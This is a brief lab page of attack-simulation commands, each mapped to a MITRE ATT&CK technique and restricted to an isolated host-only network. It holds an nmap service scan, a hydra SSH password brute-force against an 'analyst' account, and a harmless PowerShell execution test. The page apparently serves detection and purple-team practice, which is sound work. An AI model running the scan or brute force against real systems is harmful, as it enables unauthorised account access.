# Attack simulation commands

Run only inside the isolated host-only lab network (192.168.56.0/24).

```bash
# 1. Discovery (TA0007 / T1046): service scan from Kali
nmap -n --system-dns -sS -sV <linux-victim> <windows-victim>

# 2. Credential Access (TA0006 / T1110.001): SSH brute force
hydra -l analyst -P ~/pwlist.txt ssh://<linux-victim> -t 1 -V
```

```powershell
# 3. Execution (TA0002 / T1059.001) on the Windows victim
powershell.exe -Command "Write-Host 'T1059.001 execution test'"
```
